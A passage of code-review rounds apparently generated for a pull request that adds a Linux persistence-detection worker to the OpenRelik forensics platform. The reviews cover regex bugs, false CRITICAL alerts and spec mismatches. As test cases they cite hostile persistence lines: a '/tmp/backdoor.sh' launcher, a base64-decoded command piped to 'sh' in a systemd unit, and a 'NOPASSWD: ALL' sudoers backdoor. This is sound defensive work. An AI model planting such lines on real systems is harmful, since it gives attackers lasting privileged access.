7. **Command obfuscation regexes are duplicated across four parsers** (`workers/persistence/src/utils/linux_systemd.py:L355-362`, `workers/persistence/src/utils/linux_cron.py:L41-50`, `workers/persistence/src/utils/linux_shell_profiles.py:L114-119`, `workers/persistence/src/utils/linux_autostart.py:L199-212`)
   - **What this is:** Each of these four parsers checks command strings for hex escapes (`\x..`), octal escapes (`\0..`), `$IFS` token splitting, and `eval` obfuscation.
   - **Problem:** `src/utils/linux_heuristics.py` already centralizes reverse-shell, download-cradle, base64, temp-path, and hidden-path checks, but obfuscation detection stayed copy-pasted in four modules with inconsistent rules (`eval $payload` triggers in systemd and cron, requires hex/octal in shell profiles, and is missed in autostart).
   - **Fix:** Extract a single `has_obfuscated_command(text)` helper into `src/utils/linux_heuristics.py` and call it from all four parsers (~30 lines removed).
   - **If we skip it:** Identical obfuscation techniques score differently depending on which persistence file holds the command, and future pattern fixes have to be edited in four places.

Verdict: fix 1, 2, 3, 4, 5, 6, and 7 first.
Lean: -100 lines possible.
Not checked: Privileged Docker `BlockDevice` loop/NBD mounting, live dev-stack execution, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 15

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (320 passed in 3.66s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds `openrelik-worker-persistence`, a Celery background task worker that scans mounted Linux disk images and extracted files for eight startup and login persistence mechanisms (such as scheduled tasks, services, shell startup scripts, and SSH keys). It scores findings by risk, flags privileged system configs that run files from user or temporary folders, and writes both a JSON artifact (`persistence_report.json`) and a Markdown task report. Assumed load: concurrent single-process worker containers mounting multi-gigabyte disk images read-only via `BlockDevice` or scanning thousands of extracted triage files.

## Requirements
- R1: done
- R2: missing: `spec.md` R2 still requires `AnalysisContext` in `src/utils/models.py`, which was deleted as unused
- R3: done
- R4: done
- R5: missing: shell profile regexes miss chained commands after spaces (finding 2), and ANSI color escapes in default `.bashrc` files trigger false `HIGH` obfuscation findings (finding 3)
- R6: missing: `linux_cross_boundary.py` and cron/init parsers match any `/home/<user>` substring instead of executed binaries or scripts, escalating non-executed file arguments, log redirects, and `AuthorizedKeysFile` paths to `CRITICAL` (finding 1)
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Non-executed `/home/<user>` paths in system configs trigger `CRITICAL` cross-boundary findings** (`workers/persistence/src/utils/linux_cross_boundary.py:L70-98,L275-299`, `workers/persistence/src/utils/linux_cron.py:L522-527`, `workers/persistence/src/utils/linux_init.py:L117-119`)
   - **What this is:** Cross-boundary correlation checks whether a root or system config runs a program stored inside a normal user's home folder (`/home/<user>/...`), where an unprivileged user could swap the file to gain root access.
   - **Problem:** Unlike `extract_executed_temp_path`, which checks whether `/tmp/...` is actually executed, `/home/<user>` matching uses a plain substring search across the line. When `run_linux_persistence_analysis` scans `AuthorizedKeysFile /home/alice/my_keys` in `/etc/ssh/sshd_config`, `ExecStart=/usr/local/bin/backup --source /home/alice/data` in a systemd unit, or `0 2 * * * root /usr/local/bin/backup.sh > /home/alice/backup.log` in `/etc/crontab`, it overwrites the finding to `CRITICAL` (`cross_boundary_*`) and marks the key file, data folder, or log file as `target_binary_path`.
   - **Fix:** Generalize `extract_executed_temp_path` in `src/utils/linux_heuristics.py:L294-362` to extract `/home/<user>/...` paths only in command execution positions, use it in `linux_cross_boundary.py`, `linux_cron.py`, and `linux_init.py`, and skip non-command `sshd_config` directives like `AuthorizedKeysFile`.
   - **If we skip it:** Routine backup jobs, log redirects, and custom SSH key file paths produce false `CRITICAL` alerts and overwrite `linux_ssh.py`'s intended `HIGH` severity for `KEYS_FILE_IN_USER_HOME`.

2. **Shell profile regexes miss commands after `;`, `&&`, `||`, and `|` when followed by a space** (`workers/persistence/src/utils/linux_shell_profiles.py:L87-90,L110-119,L240-259`)
   - **What this is:** These regular expressions scan shell startup files (like `.bashrc` and `/etc/profile.d/*.sh`) for commands running from `/tmp`, hidden dot-folders, or `/home/<user>`.
   - **Problem:** In `TMP_EXEC_RE`, `SYSTEM_POINTS_TO_HOME_RE`, and `HIDDEN_EXEC_PATH_RE`, the trailing whitespace match (`\s*` or `\s+`) sits inside the last alternation branch (`\b(?:bash|...)\s+`) instead of after `(?:^|;|&&|\|\||\||...)`. Chained shell lines with a space after the operator, such as `[ -f /tmp/backdoor.sh ] && /tmp/backdoor.sh`, `[ -x ~/.hidden/implant ] && ~/.hidden/implant`, or `[ -f /home/alice/hook.sh ] && /home/alice/hook.sh`, emit zero findings.
   - **Fix:** Replace `TMP_EXEC_RE` and `SYSTEM_POINTS_TO_HOME_RE` with the shared `extract_executed_temp_path` and executed-home-path helpers from `linux_heuristics.py` (-8 lines), and move `\s*` outside the prefix group in `HIDDEN_EXEC_PATH_RE`.
   - **If we skip it:** Backdoors guarded by standard `[ -f ... ] && /path/to/payload` checks in `.bashrc` or `/etc/profile.d/*.sh` slip past the scanner undetected.

3. **ANSI terminal color codes in default `.bashrc` and `/etc/profile.d` files trigger `HIGH` obfuscation alerts** (`workers/persistence/src/utils/linux_heuristics.py:L64-73`)
   - **What this is:** `OBFUSCATED_CMD_PATTERN` looks for octal (`\142`) and hex (`\x62`) character escapes used to hide shell commands.
   - **Problem:** It matches `\033` and `\x1b`, which represent the ASCII `ESC` control byte (`0x1B`) used for ANSI terminal colors and window titles. Stock Ubuntu and Debian `/etc/skel/.bashrc` files (`PS1='...\[\033[01;32m\]...'`) and `/etc/profile.d/vte-2.91.sh` (`printf "\033]0;..."`) trigger `HIGH`-severity `OBFUSCATED_COMMAND` findings on every unmodified user account.
   - **Fix:** Exclude the `ESC` byte (`033` in octal, `1b` in hex) in `OBFUSCATED_CMD_PATTERN`: `r"\\[xX](?!1[bB])[0-9a-fA-F]{2}|\\(?!033)[0-7]{3}|..."`.
   - **If we skip it:** Every Ubuntu or Debian disk image generates `HIGH`-risk shell injection alerts on clean default user profiles.

4. **`spec.md` R2 still requires deleted `AnalysisContext`** (`dev/artifacts/features/worker-persistence/spec.md:L26`, `workers/persistence/src/utils/models.py`)
   - **What this is:** Requirement R2 in the feature spec lists the classes that `src/utils/models.py` defines.
   - **Problem:** `AnalysisContext` was removed from `src/utils/models.py` because nothing in the worker uses it, leaving `spec.md` out of sync with the code.
   - **Fix:** Remove `AnalysisContext` from R2 in `dev/artifacts/features/worker-persistence/spec.md:L26` (do not re-add the unused class to `models.py`).
   - **If we skip it:** The committed spec promises a public model class that does not exist in the codebase.

## Should fix

5. **Telemetry check in `test_tasks.py` calls the mock instead of asserting** (`workers/persistence/tests/test_tasks.py:L97`)
   - **What this is:** OpenTelemetry spans record task metadata (`input_files`, `task_config`, `workflow_id`) for tracing, and `test_persistence_task_standalone_files` checks that those attributes were recorded.
   - **Problem:** Line 97 runs `mock_telemetry.add_attribute_to_current_span("workflow_id", "wf-12345")`, which calls the mock object directly instead of `.assert_any_call(...)`. If `src/tasks.py` stops recording `workflow_id`, the test still passes.
   - **Fix:** Change line 97 to `mock_telemetry.add_attribute_to_current_span.assert_any_call("workflow_id", "wf-12345")`.
   - **If we skip it:** Regressions dropping the `workflow_id` span attribute will not be caught by the test suite.

Verdict: fix 1, 2, 3, 4, and 5 first.
Lean: -8 lines possible.
Not checked: Live privileged Docker `BlockDevice` mounting against a raw/qcow2/E01 image, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 16

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (322 passed in 3.71s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker (`workers/persistence/`), which analyzes mounted Linux disk images and extracted files for persistence across eight Linux mechanisms (systemd, cron/anacron, shell profiles, SSH, SysV init/`rc.local`, dynamic linker preload/conf, sudoers/PAM, and XDG autostart). It correlates cross-boundary execution into user homes or temporary directories, scores and deduplicates findings, and outputs `persistence_report.json` alongside an OpenRelik Markdown `Report`.

Assumed load: concurrent Celery workers scanning full multi-partition Linux disk images (tens of thousands of files) and extracted artifact sets, with the mediator ingesting output files and task reports concurrently.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: missing: `/var/cron/*` crontabs are classified as system config paths in `is_system_config_path`, but neither `linux_cron.py` nor `SYSTEM_CANDIDATE_GLOBS` in `linux_cross_boundary.py` scans `/var/cron/*`, so root crontabs under `/var/cron/root` or `/var/cron/tabs/root` produce zero findings.
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Root crontabs under `/var/cron/*` are never scanned** (`workers/persistence/src/utils/linux_cron.py:L157-170`, `workers/persistence/src/utils/linux_cross_boundary.py:L40-64`)
   - **What this is:** R6 requires detecting cross-boundary execution from system-level configurations including `/var/cron/*` (used on SUSE, Slackware, and BSD-style layouts such as `/var/cron/tabs/root` and `/var/cron/root`).
   - **Problem:** `is_system_config_path` checks `SPOOL_CRON_PREFIXES = ("/var/spool/cron/", "/var/cron/")`, and `scoring_engine.py:L140` also checks `/var/cron/`, but `LinuxCronParser.parse` and `SYSTEM_CANDIDATE_GLOBS` only glob `/var/spool/cron/crontabs/*` and `/var/spool/cron/*`. A root crontab at `/var/cron/tabs/root` or `/var/cron/root` executing `/home/alice/evil.sh` or `/tmp/evil.sh` produces zero findings (verified in both `root_path` and `virtual_paths` modes).
   - **Fix:** Add `/var/cron/tabs/*` and `/var/cron/*` (skipping the `tabs` directory entry) to step 3 of `LinuxCronParser.parse` and to `SYSTEM_CANDIDATE_GLOBS` in `linux_cross_boundary.py`.
   - **If we skip it:** Persistence in `/var/cron/root` or `/var/cron/tabs/root` is missed completely, breaking R6.

2. **Multi-entry `ld.so.preload` and `ld.so.conf` lines misclassify or miss cross-boundary findings** (`workers/persistence/src/utils/linux_cross_boundary.py:L99-106`, `workers/persistence/src/utils/linux_cross_boundary.py:L246-296`)
   - **What this is:** `_parse_ld_so_preload` and `_parse_ld_so_conf` split multi-entry lines (whitespace-, colon-, or comma-separated) into one `Finding` per entry, storing the entry in `details["target_path"]` (`library_path` / `directory`) while keeping the full raw line in `raw_content`.
   - **Problem:** `_SEARCH_DETAIL_KEYS` in `linux_cross_boundary.py` omits `"target_path"`, so `_search_finding_for_user_home` and `_search_finding_for_temp_path` fall back to `raw_content`, where `_extract_executed_path` only inspects the first token on the line. On `/usr/local/lib:/home/alice/libs` in `/etc/ld.so.conf`, the `/home/alice/libs` finding fails to match at line start and stays `HIGH` (`ld_so_conf_hijack`) instead of escalating to `CRITICAL` (`cross_boundary_ld_preload`). Conversely, on `/home/alice/hook.so /lib/other.so` in `/etc/ld.so.preload`, the `/lib/other.so` finding has its `target_binary_path` overwritten with `/home/alice/hook.so` and is falsely labeled `cross_boundary_ld_preload` owned by `alice`.
   - **Fix:** Add `"target_path"` to `_SEARCH_DETAIL_KEYS`, and when `finding.details.get("target_path")` is present, evaluate only that entry path instead of falling back to the whole shared `raw_content` line.
   - **If we skip it:** Colon-separated library hijack paths in `ld.so.conf` miss `CRITICAL` cross-boundary escalation, and multi-library lines in `ld.so.preload` attribute user-home ownership to unrelated entries on the same line.

## Should fix

3. **Uncommitted `linux_heuristics.py` is omitted from `spec.md` Scope** (`dev/artifacts/features/worker-persistence/spec.md:L16`)
   - **What this is:** The working tree extracts shared regexes, inline base64 decoding, and executed-path extraction into a new module `workers/persistence/src/utils/linux_heuristics.py` (with additional tests in `workers/persistence/tests/test_coverage_gaps.py`).
   - **Problem:** `spec.md` does not list `linux_heuristics.py` in Scope alongside the other `src/utils/` modules, leaving the spec out of sync with the module layout on disk.
   - **Fix:** Mention `linux_heuristics.py` in `spec.md` Scope (and stage/commit the untracked files with the worker changes).
   - **If we skip it:** The committed spec does not match the shipped module layout.

4. **Redundant `target.virtual_paths` scans after `target.glob(...)`** (`workers/persistence/src/utils/linux_systemd.py:L595-600`, `workers/persistence/src/utils/linux_pam_sudoers.py:L376-378`, `workers/persistence/src/utils/linux_pam_sudoers.py:L389-391`, `workers/persistence/src/utils/linux_autostart.py:L213-218`)
   - **What this is:** `AnalysisTarget.glob` (`models.py:L479-482`) already matches every pattern against `self.virtual_paths` in addition to `self.root_path`, and `resolve_targets` always normalizes `virtual_paths` keys (`target_resolver.py:L39-155`).
   - **Problem:** Several parsers re-iterate `target.virtual_paths` right after calling `target.glob(...)` for the same paths (such as `/var/lib/systemd/linger/*` in `linux_systemd.py` and `/etc/pam.d/*` in `linux_pam_sudoers.py`, where `vp.startswith("pam.d/")` can never match normalized keys). Meanwhile `linux_pam_sudoers.py:L377` matches `"sudoers" in vp.lower()`, which would feed non-sudoers files like `/home/alice/sudoers_notes.txt` into the sudoers parser if staged.
   - **Fix:** Remove the duplicate `target.virtual_paths` loops that `target.glob(...)` already covers, and rely on normalized `/etc/sudoers` and `/etc/sudoers.d/*` globs.
   - **If we skip it:** Extra dead branches remain in the parsers and loose files with `"sudoers"` anywhere in their path can be parsed as `/etc/sudoers`.

Verdict: fix 1, 2, 3, and 4 first.
Lean: -20 lines possible.
Not checked: Privileged Docker `BlockDevice` loop/NBD mounting and `ewfmount` against a live disk image inside a container, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 17

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (323 passed in 3.77s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds `openrelik-worker-persistence`, a Celery worker (a background job runner) that inspects mounted Linux disk images and extracted files for eight persistence mechanisms (ways attackers keep access across reboots or logins). It flags privilege boundary crossings where system configs run files from user home or temporary folders, scores and deduplicates findings, and writes both `persistence_report.json` and a Markdown task report. Assumed load: concurrent Celery workers mounting multi-partition Linux disk images (hundreds of gigabytes, hundreds of thousands of files) or scanning thousands of extracted files per workflow; file reads are capped at 1 MiB, directory globs prune unrelated subtrees (0.22s on a live workstation root filesystem), and parsers keep no shared mutable process state.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: missing: `linux_cross_boundary.py` does not inspect `finding.decoded_payload`, so Base64-encoded `/home/<user>/*` or temporary executable paths in system configurations are not promoted to `cross_boundary_*` or `CRITICAL`
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Base64-encoded cross-boundary commands miss `CRITICAL` escalation** (`workers/persistence/src/utils/linux_cross_boundary.py:L250-320`, `workers/persistence/src/utils/linux_ssh.py:L664-678`)
   - **What this is:** Cross-boundary correlation promotes system configs that run files from `/home/<user>/*` or temporary folders (`/tmp`, `/var/tmp`, `/dev/shm`) to `cross_boundary_*` findings with `CRITICAL` severity.
   - **Problem:** `_search_finding_for_user_home` and `_search_finding_for_temp_path` inspect `finding.details` and `finding.raw_content`, but skip `finding.decoded_payload` (and `linux_ssh.py:L676` checks `/home/` on `cmd_str` but not `decoded_payload`). A system service `/etc/systemd/system/a.service` with `ExecStart=/bin/sh -c "echo L2hvbWUvYWxpY2UvaW1wbGFudC5zaA== | base64 -d | sh"` or a system autostart `/etc/xdg/autostart/a.desktop` decoding `/tmp/implant.sh` already populates `decoded_payload`, yet stays `HIGH` (`systemd_service` / `xdg_autostart`) with `target_binary_path="/bin/sh"`.
   - **Fix:** Check `extract_user_home_path(finding.decoded_payload)` in `_search_finding_for_user_home`, check `extract_temp_path(finding.decoded_payload)` in `_search_finding_for_temp_path`, check `decoded_payload` alongside `cmd_str` on `linux_ssh.py:L676`, and add a regression test covering Base64-encoded system persistence paths.
   - **If we skip it:** System persistence rules that wrap `/home/<user>/*` or `/tmp/*` payloads in `base64 -d | sh` are misclassified and dropped whenever an analyst filters by `min_risk_level="CRITICAL"`.

## Nice to have

2. **Collapse repeated severity comparisons and unused `INFO_FLAGS` / `SEVERITY_ORDER`** (`workers/persistence/src/utils/scoring_engine.py:L86-95`, `workers/persistence/src/utils/scoring_engine.py:L176-213`, `workers/persistence/src/utils/scoring_engine.py:L276-281`)
   - **What this is:** `evaluate_risk_level` maps finding flags to a `RiskLevel` without downgrading an already higher severity, and `score_and_rank_findings` sorts findings from `CRITICAL` to `INFO`.
   - **Problem:** `INFO_FLAGS` has no effect because `RiskLevel.INFO` is already the fallback, `SEVERITY_ORDER` duplicates `-LEVEL_SCORE[level]`, and lines 176-213 repeat the same "keep existing higher `finding.risk_level`" check four times across 37 lines.
   - **Fix:** Delete `INFO_FLAGS` and `SEVERITY_ORDER`, compute `computed` (`HIGH`, `MEDIUM`, or `INFO`) once with set intersections (`flags & HIGH_FLAGS`, `flags & MEDIUM_FLAGS`), return `finding.risk_level if LEVEL_SCORE.get(finding.risk_level, 0) > LEVEL_SCORE[computed] else computed`, and sort by `-LEVEL_SCORE.get(f.risk_level, 0)`.
   - **If we skip it:** Behavior stays the same, with ~30 extra lines to read and maintain in the scoring engine.

3. **Remove misplaced pre-decode `decoded_payload` check in systemd loop** (`workers/persistence/src/utils/linux_systemd.py:L305-320`, `workers/persistence/src/utils/linux_systemd.py:L354-369`)
   - **What this is:** `_check_suspicious_indicators` loops over all `Exec*` commands in a systemd unit to collect threat flags.
   - **Problem:** Lines 312-315 check `extract_executed_temp_path(decoded_payload)` before `dec` is decoded on line 356 (where lines 364-368 already check `extract_executed_temp_path(dec)`). On units with multiple `Exec*` lines, later benign commands re-test the first command's `decoded_payload`.
   - **Fix:** Delete lines 312-315 (`or (decoded_payload and extract_executed_temp_path(decoded_payload) is not None)`).
   - **If we skip it:** Flag deduplication hides the duplicate flag, leaving four dead lines in the loop.

Verdict: fix 1 first.
Lean: -34 lines possible.
Not checked: Privileged Docker container build, live `BlockDevice` loop/NBD kernel mounting, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 18

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (324 passed in 3.77s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker (`workers/persistence/`) to detect Linux persistence mechanisms across mounted disk images and extracted files. It implements eight Linux persistence parsers (systemd, cron, shell profiles, SSH, SysV init/`rc.local`, dynamic linker preload, sudoers/PAM, and XDG autostart), cross-boundary execution correlation, risk scoring, and JSON plus Markdown report generation.

Assumed load: concurrent Celery workers scanning full mounted Linux disk images (with tens of thousands of files and stock system configs) and batches of extracted loose files.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Compound commands inside `sh -c "..."` cause false CRITICAL alerts** (`workers/persistence/src/utils/linux_heuristics.py:L367-410`)
   - **What this is:** `_extract_executed_path` splits a command line into shell segments and checks whether `/tmp/...` or `/home/<user>/...` is executed rather than passed to a file utility like `rm` or `cp`.
   - **Problem:** `_SEGMENT_SPLIT_RE.split(line)` splits on `&&`, `||`, `;`, and `|` even inside quotes. For a benign line like `ExecStart=/bin/sh -c "rm -f /tmp/app.pid && /usr/sbin/app"` or `0 * * * * root sh -c "cp /home/alice/data.csv /var/backups/ && /usr/bin/sync"`, the first segment becomes `sh -c "rm -f /tmp/app.pid` without its closing quote, so `_DASH_C_QUOTED_RE` fails to match and the fallback `unquoted_re.search(s)` flags `/tmp/app.pid` or `/home/alice/data.csv` as an executed path, raising a `CRITICAL` cross-boundary finding.
   - **Fix:** Split `line` on shell operators only outside single and double quotes (a small quote-aware splitter replacing `_SEGMENT_SPLIT_RE.split(line)`). Then `sh -c "..."` stays intact, `_DASH_C_QUOTED_RE` extracts the inner string, and the recursive call skips `rm`/`cp` via `_NON_EXEC_FILE_UTILS` while still catching `sh -c "rm -f /tmp/app.pid && /tmp/evil.sh"`. Add unit tests for both cases.
   - **If we skip it:** Stock Linux services and cron jobs that clean up a `/tmp/` pidfile or copy files from `/home/` inside `sh -c "... && ..."` will trigger false `CRITICAL` cross-boundary alerts on real disk images.

## Nice to have

2. **Inline `#` comments in `/etc/sudoers` are parsed as active rule tokens** (`workers/persistence/src/utils/linux_pam_sudoers.py:L150-186`)
   - **What this is:** `_parse_sudoers_file` scans non-comment sudoers rules for `NOPASSWD:`, `!authenticate`, and `/home/` or `/tmp/` paths.
   - **Problem:** Full-line comments starting with `#` are skipped, but inline `#` comments on a rule line are not stripped. A rule like `root ALL=(ALL:ALL) ALL # see /home/ops/README` or `alice ALL=(ALL) /usr/bin/id # NOPASSWD: removed` triggers a `CRITICAL` or `HIGH` finding from the comment text.
   - **Fix:** Strip inline comments (`\s+#(?!\d).*$`, preserving numeric `#UID` specs) from `line_clean` before checking `NOPASSWD` and splitting tokens.
   - **If we skip it:** Sudoers files with trailing comments that mention `/home/`, `/tmp/`, or `NOPASSWD:` will produce false findings.

Verdict: fix 1 first.
Not checked: Live `BlockDevice` disk image mounting and unmounting in a privileged Docker container, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 19

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (325 passed in 3.75s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan Linux disk images and extracted files for persistence mechanisms (systemd, cron, shell profiles, SSH, SysV init, `ld.so.preload`, sudoers/PAM, and XDG autostart) plus cross-boundary execution from system configs into user or temporary directories. It scores, deduplicates, and ranks findings into both `persistence_report.json` and an OpenRelik Markdown report. Assumed load: concurrent Celery workers scanning full Linux disk images (hundreds of systemd units and multiple user home directories) or batches of extracted files.

## Requirements
- R1: partial: `src/app.py` imports `openrelik_common.celery_utils`, which does not exist in `libs/common` on `main` (finding 1)
- R2: done
- R3: done
- R4: done
- R5: partial: `src/utils/linux_pam_sudoers.py` drops valid numeric-UID sudoers rules starting with `#<uid>` (finding 2)
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Worker crashes on import against monorepo `libs/common`** (`workers/persistence/src/app.py:L22,28`)
   - **What this is:** `src/app.py` configures the Celery app at worker startup by calling `configure_celery_app` from `openrelik_common.celery_utils`.
   - **Problem:** `libs/common/openrelik_common/` in this repository does not have a `celery_utils` module (only PyPI `openrelik-common==0.18.1` does). In the dev stack (`compose.yml`), `libs/common` is mounted first on `PYTHONPATH` and shadows PyPI, so importing `src.app` raises `ModuleNotFoundError: No module named 'openrelik_common.celery_utils'`. None of the other 23 workers in `workers/` import `celery_utils`.
   - **Fix:** Remove the `configure_celery_app` import and call to match `workers/strings/src/app.py` and the other workers, or wrap it in `try: from openrelik_common.celery_utils import configure_celery_app except ImportError: configure_celery_app = None` if the 0.18.1 Redis prefetch settings are required in standalone production images.
   - **If we skip it:** Running this worker in the dev stack or testing against local `libs/common` (`--with-editable ../../libs/common`) fails immediately on startup.

2. **Numeric-UID sudoers backdoor rules are silently skipped** (`workers/persistence/src/utils/linux_pam_sudoers.py:L114`)
   - **What this is:** `_parse_sudoers_file` skips blank lines and comment lines before scanning for `NOPASSWD`, `!authenticate`, and untrusted binary paths.
   - **Problem:** Line 114 skips every line starting with `#`, even though `sudoers(5)` allows numeric UIDs like `#1000 ALL=(ALL) NOPASSWD: ALL` (which line 116 already tries to preserve via `#(?!\d)` for inline comments). A file `/etc/sudoers.d/uid-backdoor` containing `#1000 ALL=(ALL) NOPASSWD: ALL` produces zero findings.
   - **Fix:** Change line 114 to `if not line_clean or (line_clean.startswith("#") and not re.match(r"^#\d+\b", line_clean)):` and add a unit test in `tests/test_linux_pam_sudoers.py`.
   - **If we skip it:** Attackers using UID-based sudoers rules bypass the sudoers persistence check completely.

## Should fix

3. **Triple backticks in evidence files break Markdown code fences** (`workers/persistence/src/utils/report_generator.py:L348-373`)
   - **What this is:** `format_finding_code_blocks` embeds `finding.raw_content` and `finding.decoded_payload` inside fenced Markdown code blocks in the OpenRelik task report.
   - **Problem:** It always uses a fixed three-backtick fence (` ``` `). If an attacker-controlled script, systemd unit, or decoded base64 payload contains a line with ` ``` `, the code block closes early and the rest of the payload renders as raw Markdown in the web UI.
   - **Fix:** Compute a fence longer than any backtick run inside the text (for example, `fence = "`" * max(3, max((len(m.group(0)) for m in re.finditer(r"`+", text)), default=0) + 1)`) and use it for both `raw` and `decoded`.
   - **If we skip it:** Crafted evidence files can corrupt report layout or inject arbitrary Markdown links and headings into analyst reports.

Verdict: fix 1, 2, and 3 first.
Not checked: Privileged Docker `BlockDevice` mounting against a real disk image, live dev-stack execution (`compose.yml`), and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 20

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (326 passed in 3.76s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan mounted Linux disk images and standalone extracted files for persistence mechanisms. It covers eight persistence areas (systemd, cron/anacron, shell profiles, SSH, SysV init/`rc.local`, dynamic linker preload, sudoers/PAM, and XDG autostart), flags cross-boundary execution from system configs into user home or temporary directories, scores and deduplicates findings, and writes both `persistence_report.json` and an OpenRelik Markdown task report.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Launcher arguments trigger false CRITICAL cross-boundary findings** (`workers/persistence/src/utils/linux_heuristics.py:L439-452`)
   - **What this is:** `_extract_executed_path` checks whether a command executes a file under `/home/<user>/` or `/tmp/`, `/var/tmp/`, `/dev/shm/`, `/run/shm/`.
   - **Problem:** When the first token is in `_EXEC_LAUNCHERS` (such as `python3`, `nice`, `timeout`, `sudo`, or `start-stop-daemon`) and has no `-c` flag, lines 447-452 search the entire command string for any temp or home path. Common benign system commands like `python3 /usr/sbin/backup.py --src /home/alice/docs`, `nice -n 19 rm -rf /tmp/app-cache`, and `start-stop-daemon --start --pidfile /tmp/svc.pid --exec /usr/sbin/svc` return `/home/alice/docs`, `/tmp/app-cache`, and `/tmp/svc.pid`, escalating them to `CRITICAL` cross-boundary findings.
   - **Fix:** For wrapper launchers (`sudo`, `su`, `env`, `nohup`, `exec`, `setsid`, `nice`, `ionice`, `timeout`, `daemon`), strip the wrapper and its option tokens and re-check the wrapped command so `_NON_EXEC_FILE_UTILS` (like `rm`) are still skipped. For interpreters (`sh`, `bash`, `python*`, `perl`, `ruby`, `php`, `node`, `source`, `.`), check only the first non-option script argument instead of scanning all later flags and paths; for `start-stop-daemon`, check only the `--exec`/`-x`/`--startas`/`-a` value. Add regression tests for these benign lines in `tests/`.
   - **If we skip it:** Stock Linux disk images with routine `/etc/init.d/*`, `/etc/cron.*`, or `/etc/systemd/system/*` scripts produce false `CRITICAL` cross-boundary alerts.

## Nice to have

2. **Inline comments break `Keyword=Value` lines in `sshd_config`** (`workers/persistence/src/utils/linux_ssh.py:L303-320`)
   - **What this is:** `parse_sshd_line` splits an `sshd_config` line into a keyword and value.
   - **Problem:** Inline comments (` # ...`) are stripped in the whitespace-separated branch (lines 316-317) but not in the `=`-separated branch (lines 303-310). A line like `PermitRootLogin=yes # temporary` parses as value `"yes # temporary"`, which misses the `value.strip().lower() == "yes"` check.
   - **Fix:** Apply the same unquoted ` #` comment stripping to `val` in the `=` branch (or strip it once after parsing `kw, val`).
   - **If we skip it:** `PermitRootLogin=yes` or `PermitEmptyPasswords=yes` written with `=` and a trailing comment is silently ignored.

Verdict: fix 1 first.
Not checked: Live `BlockDevice` mounting of a real disk image in privileged Docker, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 21

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (327 passed in 3.77s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to find Linux persistence mechanisms on mounted disk images and extracted files. It runs eight persistence parsers, cross-boundary privilege checks, risk scoring, and outputs both `persistence_report.json` and an OpenRelik Markdown task report. Assumed load: single-concurrency worker containers analyzing full Linux disk images (tens of thousands of files) or batches of extracted artifacts.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Benign systemd services with `/tmp` arguments are scored CRITICAL** (`workers/persistence/src/utils/scoring_engine.py:L111-113`, `L160-163`)
   - **What this is:** `evaluate_risk_level` promotes system services, cron jobs, PAM configs, and sudoers rules to `CRITICAL` if they execute from `/tmp`, `/var/tmp`, or `/dev/shm`.
